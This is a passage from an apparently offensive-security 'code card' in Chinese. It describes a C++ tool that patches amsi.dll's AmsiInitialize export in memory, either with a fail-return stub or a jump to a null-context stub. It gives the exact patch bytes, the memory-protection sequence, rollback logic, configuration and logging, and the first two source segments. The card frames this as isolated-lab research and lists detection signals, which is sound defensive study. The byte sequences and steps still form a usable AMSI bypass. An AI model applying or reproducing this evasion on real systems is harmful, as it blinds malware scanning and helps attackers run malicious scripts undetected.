# AMSI AmsiInitialize 返回值补丁或空上下文（R-C2X-192）

语言/运行时：C++17（MSVC x64；仅当前进程） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集）、`amsi.dll` 10.0.19041+ ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；`amsi.dll` 已加载且位于 System32、`.text` 页可临时改保护；无跨进程权限 ｜ 动作：`GetModuleHandleW(L"amsi.dll")（未加载时默认跳过，--load 时 LoadLibraryW）→ GetProcAddress("AmsiInitialize") → VirtualProtect → 方案 A 写入 B8 05 00 00 80 C3（mov eax,0x80000005; ret）使初始化失败、*amsiContext 保持 NULL；方案 B 跳入自写桩先把 *amsiContext 置空再返回 S_OK → FlushInstructionCache → 还原基线保护 → 探针调用 AmsiInitialize/AmsiOpenSession/AmsiScanBuffer，访问冲突时回滚` ｜ 占位符：`<APP_NAME>`、`<PATCH_MODE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-192 的完整可编译 C++17 单文件实现，源文件保存为 `AmsiInitialize返回失败补丁.cpp`（UTF-8 无 BOM）。程序只在**自己的当前进程**内定位 `amsi.dll` 的 `AmsiInitialize` 导出，保存入口原 16 字节并写备份文件，临时把 `.text` 页改为可写后按 `<PATCH_MODE>` 写入一种补丁：**方案 A（`fail`）**写入 6 字节 `B8 05 00 00 80 C3`（`mov eax,0x80000005; ret`），使 `AmsiInitialize` 返回失败且不写 `*amsiContext`；**方案 B（`null-context`）**在自有可执行页写一个 15 字节桩（把 `*amsiContext` 置空后返回 `S_OK`），入口改为 12 字节 `mov rax,imm64; jmp rax` 跳入该桩。随后刷新指令缓存、恢复基线保护、回读校验，并按条件执行 `AmsiInitialize(L"<APP_NAME>", &ctx)` 与下游 `AmsiOpenSession`/`AmsiScanBuffer` 探针，用于在隔离靶场观察 AMSI 初始化失败、下游整链失效与访问冲突回滚，以及对应遥测差异。

方案 A 对应「初始化直接失败」：调用方收到失败 HRESULT，正确实现应停止后续 AMSI 调用；若调用方忽略失败、继续把 `NULL` 上下文传给 `AmsiOpenSession`/`AmsiScanBuffer`，可能得到失败 HRESULT 或触发访问冲突，此时探针捕获异常并回滚入口。方案 B 对应「返回成功但上下文为空」：只检查 `S_OK` 的调用方会带着空上下文继续调用下游，失败分支与回滚在 `--probe` 中显式演示。`amsi.dll` 未在当前进程加载时默认跳过并记录，不强行加载；确需在自有靶场加载时使用 `--load`。

只在已授权隔离靶场、自有测试虚拟机或自建测试进程内演示；不跨进程改写、不注入 `powershell.exe` 等既有进程、不修改磁盘 `amsi.dll`、不写真实地址、凭据、密钥与恶意载荷，不提交编译产物。补丁只在当前进程内有效，进程退出即消失；`--restore` 可在进程内恢复入口。机制与观测依据 [AMSI 机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md)、[AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 与库内官方文档归档；本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。

### 调用链关键约定与易错点

1. **函数签名与返回值语义**。`amsi.h` 中 `HRESULT AmsiInitialize(LPCWSTR appName, HAMSICONTEXT *amsiContext)`：`appName` 是应用名、版本或 GUID 字符串，`amsiContext` 是输出参数，成功后返回 `S_OK` 并写出必须传给后续所有 AMSI 调用的 `HAMSICONTEXT`，失败返回 `HRESULT` 错误码（见库内 [nf-amsi-amsiinitialize.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiinitialize.md) 第 52–64 行）。因此调用方必须先把句柄初始化为 `NULL`，再检查 `FAILED(hr)`；本卡方案 A 只写 `EAX` 与 `ret`，不触碰第二参数，`*amsiContext` 保持调用方预置的 `NULL`。下游 `AmsiOpenSession(HAMSICONTEXT, HAMSISESSION*)` 与 `AmsiScanBuffer(HAMSICONTEXT, PVOID, ULONG, LPCWSTR, HAMSISESSION, AMSI_RESULT*)` 都以 `AmsiInitialize` 返回的上下文为第一参数（见 [nf-amsi-amsiopensession.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiopensession.md) 第 57–67 行、[nf-amsi-amsiscanbuffer.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiscanbuffer.md) 第 57–85 行），上下文为空或非法时整链失效。

2. **方案 A 的 6 字节桩与 `0x80000005` 说明**。x64 调用约定返回值在 `EAX`、栈由调用方清理，故桩为 `B8 <imm32> C3` 共 6 字节。需求行指定字节为 `B8 05 00 00 80 C3`，小端立即数是 `0x80000005`；需求行括号里写作 `E_FAIL`，但 Windows SDK 的 `E_FAIL` 实际是 `0x80004005`，两者不同。本卡按需求字节写入、常量命名为 `kFailHr = 0x80000005u`，探针只按 `FAILED(hr)`（最高位为 1 且不等于 `S_OK`）与 `ctx == NULL` 判定，不依赖具体失败码。该桩不写 `*amsiContext`、不分配资源，也不会返回 `S_OK`。x86 需要不同的返回约定，本卡编译期与运行期只接受 x64，不支持 32 位进程。

3. **方案 B 的跳转与自写桩**。`AmsiInitialize` 前两参数在 x64 下分别是 `RCX=appName`、`RDX=amsiContext`。入口补丁用 12 字节 `48 B8 <8 字节小端桩地址> FF E0`（`mov rax,imm64; jmp rax`），不依赖入口与桩的距离，避免 5 字节相对跳转的 ±2 GiB 限制；代价是覆盖 12 字节并改写易失寄存器 `RAX`（函数入口处允许）。自写桩 15 字节为 `48 85 D2`（`test rdx,rdx`）、`74 07`（`jz +7`，为空指针时跳过写入）、`48 C7 02 00 00 00 00`（`mov qword ptr [rdx],0`）、`31 C0`（`xor eax,eax` 即 `S_OK`）、`C3`（`ret`）：先把 `*amsiContext` 置空再返回成功，使只看 `HRESULT` 的调用方持空上下文进入下游。桩页由 `VirtualAlloc` 分配为 `PAGE_READWRITE`，写码刷新指令缓存后改为 `PAGE_EXECUTE_READ`；分配在私有页、进程退出由系统回收。启用 CFG/CET/ACG 或 EDR 对可执行页有额外约束时，间接跳转与私有可执行页的实际限制属**未核实项**，失败路径回滚入口。

4. **原字节、页保护与 `FlushInstructionCache`**。两种模式统一保存入口起 16 字节（覆盖 6/12 字节补丁），备份文件为 `orig_hex=<16 字节大写十六进制>`。写入前用 `VirtualQuery` 核对入口为 `MEM_COMMIT`/`MEM_IMAGE` 且 16 字节落在同一区域、基线保护不是 `PAGE_NOACCESS`/`PAGE_GUARD`；`VirtualProtect(..., PAGE_EXECUTE_READWRITE, &old)` 按 4 KiB 页改保护，`volatile` 逐字节写后 `MemoryBarrier` 与 `FlushInstructionCache(GetCurrentProcess(), addr, len)`，回读比对，最后以基线保护值写回而非统一 `PAGE_EXECUTE_READ`。两次 `VirtualProtect` 之间可写窗口只覆盖写入与回读，轮询页保护容易错过；应结合入口字节、页保护基线变化与磁盘映像对比。任何写入、刷新、回读或恢复保护失败都按已保存原字节回滚并**再次恢复基线保护**；回滚仍失败时退出非 0 并提示重启自建靶场进程或恢复快照。

5. **下游链失效、宿主重试与回滚**。方案 A 下 `AmsiInitialize` 每次调用都返回失败（入口已被改写，重试同样失败），方案 B 下每次调用都返回 `S_OK` 但 `ctx == NULL`。调用方若检查 `HRESULT` 并停止（例如 PowerShell 7.x 在初始化失败后短路扫描），后续 `AmsiOpenSession`/`AmsiScanBuffer` 不会发生；若调用方忽略失败或只看 `S_OK`，会在空上下文上调用下游，可能返回失败 HRESULT，也可能触发访问冲突。程序用 MSVC SEH `__try/__except` 包住探针调用（构建加 `/EHa`）：方案 B 默认直接模拟忽略 `S_OK` 后续调用的宿主，`AmsiOpenSession(NULL)` 或 `AmsiScanBuffer(NULL)` 触发异常时记 `probe.access_violation` 并立即回滚入口；方案 A 需要 `--force-call-chain` 才模拟该行为。探针本身只使用自备无害字符串 `cskf-lab-probe-content`，不执行、不下载任何脚本。

6. **模块未加载、System32 校验与版本前提**。`LoadLibraryW(L"amsi.dll")` 不带完整路径存在搜索顺序风险；程序先 `GetModuleHandleW(L"amsi.dll")`，已加载时用 `GetModuleFileNameW` 与 `GetSystemDirectoryW` 比对，路径必须等于 `<SystemDir>\amsi.dll`（忽略大小写），否则拒绝并退出 3。未加载时默认跳过并记 `module.not_loaded` 后退出 0，不改内存；只有 `--load` 才在自有隔离靶场进程中加载，加载失败按 `E_NOT_FOUND` 退出 1。导出地址用 `VirtualQuery` 确认位于 `amsi.dll` 的 `MEM_IMAGE` 映像内，防止导出钩子或转发器误导写入。`amsi.dll` 版本基线为 10.0.19041+；程序检查模块与导出存在，但不解析文件版本号，版本条件需在靶场核对系统版本。

7. **与库内相邻卡的对照**。`AmsiScanBuffer补丁`（R-C2X-29，[AmsiScanBuffer补丁.md](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md)）改写扫描导出使每次扫描返回 `E_INVALIDARG`，本卡改写初始化导出，使上下文无法建立或为空；`AMSI反射降级`（R-C2X-30，[AMSI反射降级.md](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AMSI反射降级.md)）在 PowerShell 5.1 进程内改托管静态字段，不动 `amsi.dll` 页面。三者检测信号不同：本卡留下 `amsi.dll!AmsiInitialize` 入口字节改写（`B8 05 00 00 80 C3` 或 `48 B8 .. FF E0`）与私有可执行桩页，初始化失败类遥测表现为 `init-True`/`ScanContent-InitFail`（若宿主为 PowerShell），而扫描返回失败类表现为 `AmsiScanBuffer-<hr>`；本卡不提供注入其他进程的手段。

## 配置、占位符与日志

占位符按 D02 第 2.1 节四层注入规则读取，只列本卡用到的项；`<APP_NAME>`、`<PATCH_MODE>` 是本卡专用占位符，沿用同一套命令行/环境变量/JSON/编译宏合并与校验规则，不写入 D02 固定表；`<CONFIG_FILE>`、`<LOG_LEVEL>` 为 D02 固定表项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > 默认；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别不写 |
| `<APP_NAME>` | string，默认 `cskf-lab-host`；1–128 字符，仅 `[A-Za-z0-9._-]` | `app_name` | `CSKF_APP_NAME` | `CSKF_APP_NAME_DEFAULT` | `--app-name` | 传给 `AmsiInitialize` 的应用标识字符串，须可转为 UTF-16 |
| `<PATCH_MODE>` | enum，默认 `fail`；取值 `fail` 或 `null-context` | `patch_mode` | `CSKF_PATCH_MODE` | `CSKF_PATCH_MODE_DEFAULT` | `--patch-mode` | 选择方案 A（失败返回）或方案 B（跳入自写桩置空上下文） |

本卡自有程序选项（不是 D02 占位符）：`--selftest`（只校验配置并输出将写入的字节，不调用 `LoadLibraryW`/`VirtualAlloc`/`VirtualProtect`、不碰内存）、`--restore`（按备份文件或磁盘 System32 `amsi.dll` 导出表恢复 16 字节入口）、`--backup <file>`（备份/恢复文件路径，≤260 字符，默认 `./amsi_init_backup.txt`）、`--load`（`amsi.dll` 未加载时在自有隔离靶场进程内 `LoadLibraryW` 加载）、`--probe`/`--no-probe`（默认探测）、`--force-call-chain`（方案 A 失败后仍模拟空上下文调用下游以观察失效与回滚）、`--help`。

合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏。默认配置文件不存在时跳过文件层；显式 `--config` 或 `CSKF_CONFIG` 不存在/不可读退出 1（拒绝访问退出 4）；JSON 语法、BOM、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB 退出 3（`E_JSON`）；已知字段非字符串退出 3（`E_VERIFY`）；`<LOG_LEVEL>`/`<PATCH_MODE>` 非枚举或 `<APP_NAME>` 格式不符、`--backup` 路径非法退出 1（`E_ARG`）；未知字段按语法校验后忽略，不打印字段值。

隔离靶场 `cskf.json` 示例（仅本卡字段）：

```json
{
  "log_level": "INFO",
  "app_name": "cskf-lab-host",
  "patch_mode": "null-context"
}
```
条件：仅在隔离靶场的临时目录使用；不含真实令牌、凭据与主机信息，测试后删除，不提交入库。
检测/噪声：读取配置文件本身不产生目标侧改动；`config.loaded` 只记合并后的日志级别、模式、应用名与开关标记，不打印配置原文或内存地址。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `amsiinitpatch`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节），可选 `err`、`bytes`、`duration_ms`。事件名：`config.loaded`、`fatal`、`selftest.begin`、`selftest.ok`、`module.load`、`module.loaded`、`module.not_loaded`、`module.reject`、`export.resolved`、`query.ok`、`backup.written`、`backup.read`、`disk.orig`、`patch.protect`、`patch.applied`、`patch.already_patched`、`patch.rollback`、`stub.allocated`、`probe.init`、`probe.result`、`probe.short_circuit`、`probe.chain_failed`、`probe.access_violation`、`probe.skipped`、`restore.not_needed`、`restore.applied`、`restore.unknown_bytes`、`run.ok`。

一条虚构的成功流程日志示例（地址、时间戳均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"amsiinitpatch","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO patch_mode=null-context app_name=cskf-lab-host selftest=0 restore=0 load=0 probe=1"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"amsiinitpatch","event":"module.loaded","session_id":"","task_id":"","rc":0,"msg":"amsi.dll located in System32: base=0x7FFB12340000"}
{"ts":"2026-12-23T08:00:00.126Z","level":"INFO","component":"amsiinitpatch","event":"export.resolved","session_id":"","task_id":"","rc":0,"msg":"AmsiInitialize resolved: addr=0x7FFB1234A2B0"}
{"ts":"2026-12-23T08:00:00.127Z","level":"INFO","component":"amsiinitpatch","event":"query.ok","session_id":"","task_id":"","rc":0,"msg":"entry baseline: MEM_IMAGE protect=0x20 entry_len=16"}
{"ts":"2026-12-23T08:00:00.128Z","level":"INFO","component":"amsiinitpatch","event":"backup.written","session_id":"","task_id":"","rc":0,"msg":"original 16-byte entry saved before patch","bytes":16}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"amsiinitpatch","event":"stub.allocated","session_id":"","task_id":"","rc":0,"msg":"null-context stub allocated RX: 0x000001F000000000","bytes":15}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"amsiinitpatch","event":"patch.applied","session_id":"","task_id":"","rc":0,"msg":"AmsiInitialize entry overwritten with jump to stub: 48 B8 00 00 00 00 F0 01 00 00 FF E0","bytes":12}
{"ts":"2026-12-23T08:00:00.132Z","level":"INFO","component":"amsiinitpatch","event":"probe.init","session_id":"","task_id":"","rc":0,"msg":"AmsiInitialize returned 0x00000000 context=NULL"}
{"ts":"2026-12-23T08:00:00.133Z","level":"INFO","component":"amsiinitpatch","event":"probe.chain_failed","session_id":"","task_id":"","rc":0,"msg":"AmsiOpenSession(NULL) returned 0x80070057"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、地址、字节与结果码，不含凭据、载荷内容或真实主机信息。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；补丁写入、回读与保护恢复成功且探针符合预期；入口已是已知补丁时的幂等跳过；`--restore` 成功或无需恢复；`amsi.dll` 未加载时跳过并记录 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值；`<LOG_LEVEL>`/`<PATCH_MODE>` 非枚举；`<APP_NAME>` 格式不符；`--backup` 或 `--config` 路径为空/非法/超 260 字符；显式配置文件不存在（`E_ARG`）；`--load` 时 `LoadLibraryW` 失败（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` | `GetProcAddress` 导出缺失或不在 `amsi.dll` 映像内；`VirtualAlloc`/`VirtualProtect`/`FlushInstructionCache` 非权限错误；备份文件写入 I/O 错误；回滚失败；未预期 C++ 异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容（`E_JSON`）；已知字段非字符串；非 x64 构建；加载的 `amsi.dll` 不在 System32；入口非 `MEM_IMAGE`/区域不足 16 字节；写入回读不符；探针返回值/上下文不符或探针访问冲突；备份格式非法；磁盘 PE 导出表解析失败；`--restore` 遇到未知入口字节（`E_VERIFY`） |
| 4 | `E_PERM` | `VirtualProtect` 返回 `ERROR_ACCESS_DENIED`；备份文件写入或配置文件读取被拒；备份读取被拒 |

构建：`cl /nologo /EHa /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS AmsiInitialize返回失败补丁.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `AmsiInitialize返回失败补丁.exe`，编译产物不提交；`/EHa` 使部分 SEH 异常也可进入 `catch(...)` 触发回滚）。
校验：`AmsiInitialize返回失败补丁.exe --selftest`（仅解析四层配置并输出目标字节与长度，退出 0 表示配置与占位符校验通过，不加载模块、不改内存；可加 `--patch-mode null-context` 或 `--config ./cskf.json` 复验）。

## 代码单元

源码按职责分为 14 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `AmsiInitialize返回失败补丁.cpp`。

### 1. 文件头、编译期默认值、常量与错误类型

本段给出 `AmsiInitialize返回失败补丁.cpp` 的编译前提、头文件、三个占位符编译期默认宏、补丁长度与上限常量、AMSI 导出函数指针类型以及受控异常 `PatchError`。它不调用系统 API，只提供后续各段共享的编译期配置与错误载体；`PatchError` 把 D02 退出码与短码带到 `main` 统一记录。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 1/14 段：文件头、编译期默认值、常量与错误类型
// AmsiInitialize返回失败补丁.cpp — R-C2X-192：AMSI AmsiInitialize 返回值补丁或空上下文
// （C++17，MSVC x64，仅当前进程；仅用于已授权隔离靶场/自建测试虚拟机/自有测试进程）
// 调用链：GetModuleHandleW(L"amsi.dll")（未加载时默认跳过，--load 时 LoadLibraryW）
//   -> GetProcAddress("AmsiInitialize") -> VirtualProtect -> 方案 A fail 桩 / 方案 B 跳入自写桩
//   -> FlushInstructionCache -> 恢复基线保护 -> 可选调用链探针 -> 访问冲突时回滚
// 配置（R-C2X-D02）：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏；stderr JSON Lines；退出码 0–4。
// 安全边界：不跨进程、不改磁盘 amsi.dll、不注入其它进程、不写真实地址/凭据/密钥与恶意载荷。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10/11 目标版本，保证 Win32 API 声明完整
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef NOMINMAX
#define NOMINMAX
#endif
#include <windows.h>
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <exception>
#include <string>
#include <vector>

// 三个编译期默认宏只在命令行、CSKF_* 环境变量与 JSON 字段均缺省时兜底，取值仅为隔离靶场占位符默认。
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_APP_NAME_DEFAULT
#define CSKF_APP_NAME_DEFAULT "cskf-lab-host"
#endif
#ifndef CSKF_PATCH_MODE_DEFAULT
#define CSKF_PATCH_MODE_DEFAULT "fail"
#endif

namespace {
// PFN_AmsiInitialize：AmsiInitialize(LPCWSTR appName, HAMSICONTEXT *amsiContext) 的 x64 调用签名；
// 成功返回 S_OK 并写出上下文；失败返回 HRESULT 且不保证写入 *amsiContext。
using PFN_AmsiInitialize = HRESULT (WINAPI*)(LPCWSTR, PVOID*);
// PFN_AmsiOpenSession：AmsiOpenSession(HAMSICONTEXT, HAMSISESSION*)；空上下文可能返回失败或访问冲突。
using PFN_AmsiOpenSession = HRESULT (WINAPI*)(PVOID, PVOID*);
// PFN_AmsiScanBuffer：AmsiScanBuffer(ctx, buffer, length, contentName, session, result)，result 为 AMSI_RESULT*。
using PFN_AmsiScanBuffer = HRESULT (WINAPI*)(PVOID, LPCVOID, ULONG, LPCWSTR, PVOID, INT*);

// 补丁长度：fail 桩 6 字节（mov eax,imm32; ret）；null-context 跳转 12 字节（mov rax,imm64; jmp rax）。
constexpr DWORD kFailLen = 6, kJumpLen = 12;
// 入口原字节固定保存 16 字节，覆盖两种补丁的覆盖长度并统一备份与回滚。
constexpr DWORD kOrigLen = 16;
// 自写桩按 4 KiB 页分配，代码长度上限 64 字节；配置与 PE 读取上限防止异常文件耗尽内存。
constexpr DWORD kStubPageSize = 4096, kMaxStubLen = 64;
constexpr DWORD kMaxCfgBytes = 1048576, kMaxPeBytes = 16777216;
// 方案 A 桩返回的失败 HRESULT：需求行指定字节 B8 05 00 00 80 C3 即 0x80000005（小端）；
// 注意 Windows SDK 的 E_FAIL 为 0x80004005，本卡判据只要求返回非 S_OK 的失败 HRESULT。
constexpr uint32_t kFailHr = 0x80000005u;
// S_OK 值为 0，用于比较初始化与下游调用是否成功。
constexpr uint32_t kHrOk = 0u;
// 日志阈值：0=DEBUG、1=INFO、2=WARN、3=ERROR；配置合并前默认 INFO。
int g_logLevel = 1;

// PatchError：携带 D02 第 5.1 节退出码（0–4）与第 5.2 节错误短码到 main 统一记录；
// detail 写入日志 err 字段，不抛其它异常类型。
struct PatchError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    PatchError(int c, const char* sc, std::string d) : code(c), shortCode(sc), detail(std::move(d)) {}
};
```
条件：见卡头前提；本段另需以 MSVC 19.3x x64、Windows SDK 10.0.22621 编译，仅当前进程内使用；三个默认宏可在编译命令行覆盖，但只能是占位符默认值。
检测/噪声：无独立行为，随主流程（配置合并、模块定位与补丁写入）触发；本段只有编译期声明与静态存储，不产生文件、进程或内存保护事件。

### 2. JSON Lines 日志、文本转换、十六进制与 HRESULT 辅助

本段实现 `stderr` 上的 D02 JSON Lines 日志与通用辅助：`levelOf` 解析级别名，`jsonEscape`/`oneLine` 清理单行消息，`utcNow` 生成 UTC 毫秒时间戳，`emitLog` 按阈值过滤并输出固定字段；`toWide`、`winErr`、`hexEncode`/`hexDecode`、`formatHr`/`formatHex32`/`formatPtr` 与 `hrFailed` 服务后续参数转换、备份文本与日志展示。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 2/14 段：JSON Lines 日志、文本转换、十六进制与 HRESULT 辅助
// levelOf：把日志级别名映射为 0..3 阈值；非法名称返回 -1，由配置校验按 E_ARG 拒绝。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义引号、反斜杠与 C0 控制字符，UTF-8 多字节原样保留，不抛异常。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：生成 RFC 3339 UTC 毫秒时间戳（带 Z）；gmtime_s 失败时 tm 保持零值，不抛异常。
std::string utcNow() {
    // 取系统时钟毫秒数，拆分为秒与毫秒两部分
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{};
    gmtime_s(&utc, &sec);
    // 按固定宽度格式化 UTC 日期时间，毫秒取余数
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// oneLine：把换行、制表与其它控制字符替换为空格并截断到 maxLen 字节，保证 JSONL 单行与 msg 长度上限。
std::string oneLine(const std::string& s, size_t maxLen) {
    std::string out;
    out.reserve(std::min<size_t>(s.size(), maxLen));
    for (unsigned char c : s) {
        if (out.size() >= maxLen) break;
        out += (c < 0x20 || c == 0x7F) ? ' ' : static_cast<char>(c);
    }
    return out;
}
// emitLog：按 D02 第 4 节向 stderr 输出单行 JSON Lines；component 固定 amsiinitpatch，
// session_id/task_id 恒为空串；lvl 低于阈值直接返回；可选 err/bytes/duration_ms 仅在提供时出现。
void emitLog(const char* levelName, int lvl, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1, long long duration_ms = -1) {
    // 阈值过滤：低于当前日志级别的消息直接丢弃，避免 DEBUG 噪声
    if (lvl < g_logLevel) return;
    // 固定字段按 D02 4.1 拼接；msg 做单行化、长度限制与 JSON 转义，防止破坏行结构
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"amsiinitpatch\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(oneLine(msg, 256)) + "\"";
    // 可选 err 仅在非空时输出，同样限长并转义
    if (err && *err) line += ",\"err\":\"" + jsonEscape(oneLine(err, 256)) + "\"";
    // 可选 bytes 与 duration_ms 仅非负时输出，用于记录写入字节数与耗时
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);
    // 写 stderr 并立即刷新；写失败不影响退出码与主流程
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// toWide：把 argv/配置中的 ANSI 文本按系统代码页转为 UTF-16；空串或转换失败返回空串。
std::wstring toWide(const char* s) {
    if (!s || !*s) return {};
    // 两次调用：先查询所需宽字符数（含结尾 NUL），再分配并转换
    int n = MultiByteToWideChar(CP_ACP, 0, s, -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_ACP, 0, s, -1, &w[0], n);
    // 去掉结尾 NUL，保留纯文本
    w.resize(static_cast<size_t>(n - 1));
    return w;
}
// winErr：固定格式输出 Win32 错误码，不调用 FormatMessage，避免本地化差异。
std::string winErr(DWORD e) {
    char b[64];
    std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
// hexEncode：把字节序列编码为大写十六进制、每字节以空格分隔的文本，用于自检输出、日志备份。
std::string hexEncode(const std::vector<uint8_t>& v) {
    static const char kHex[] = "0123456789ABCDEF";
    std::string out;
    for (size_t i = 0; i < v.size(); ++i) {
        if (i) out += ' ';
        out += kHex[(v[i] >> 4) & 0x0F];
        out += kHex[v[i] & 0x0F];
    }
    return out;
}
// hexDecode：忽略空白，把十六进制文本解为恰好 want 字节；奇数位、非法字符或长度不符返回 false。
bool hexDecode(const std::string& text, size_t want, std::vector<uint8_t>& out) {
    // 先收集半字节并跳过空白与换行
    std::vector<uint8_t> nibbles;
    for (unsigned char c : text) {
        int d = -1;
        if (c >= '0' && c <= '9') d = c - '0';
        else if (c >= 'a' && c <= 'f') d = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') d = c - 'A' + 10;
        else if (c == ' ' || c == '\t' || c == '\r' || c == '\n') continue;
        else return false;
        nibbles.push_back(static_cast<uint8_t>(d));
    }
    if (nibbles.size() != want * 2) return false;
    out.clear();
    // 每两个半字节合成一字节，高半字节在前
    for (size_t i = 0; i < want; ++i)
        out.push_back(static_cast<uint8_t>((nibbles[2 * i] << 4) | nibbles[2 * i + 1]));
    return true;
}
// formatHr / formatHex32 / formatPtr：把 HRESULT、DWORD 与指针输出为固定十六进制文本，只用于日志与自检展示。
std::string formatHr(uint32_t hr) {
    char b[24];
    std::snprintf(b, sizeof(b), "0x%08X", hr);
    return b;
}
std::string formatHex32(uint32_t v) {
    char b[32];
    std::snprintf(b, sizeof(b), "0x%lX", static_cast<unsigned long>(v));
    return b;
}
std::string formatPtr(const void* p) {
    char b[32];
    std::snprintf(b, sizeof(b), "0x%llX", static_cast<unsigned long long>(reinterpret_cast<uintptr_t>(p)));
    return b;
}
// hrFailed：按最高位判断 HRESULT 是否失败（等价 FAILED(hr)），用于校验方案 A 的返回语义。
bool hrFailed(uint32_t hr) { return (hr & 0x80000000u) != 0; }
```
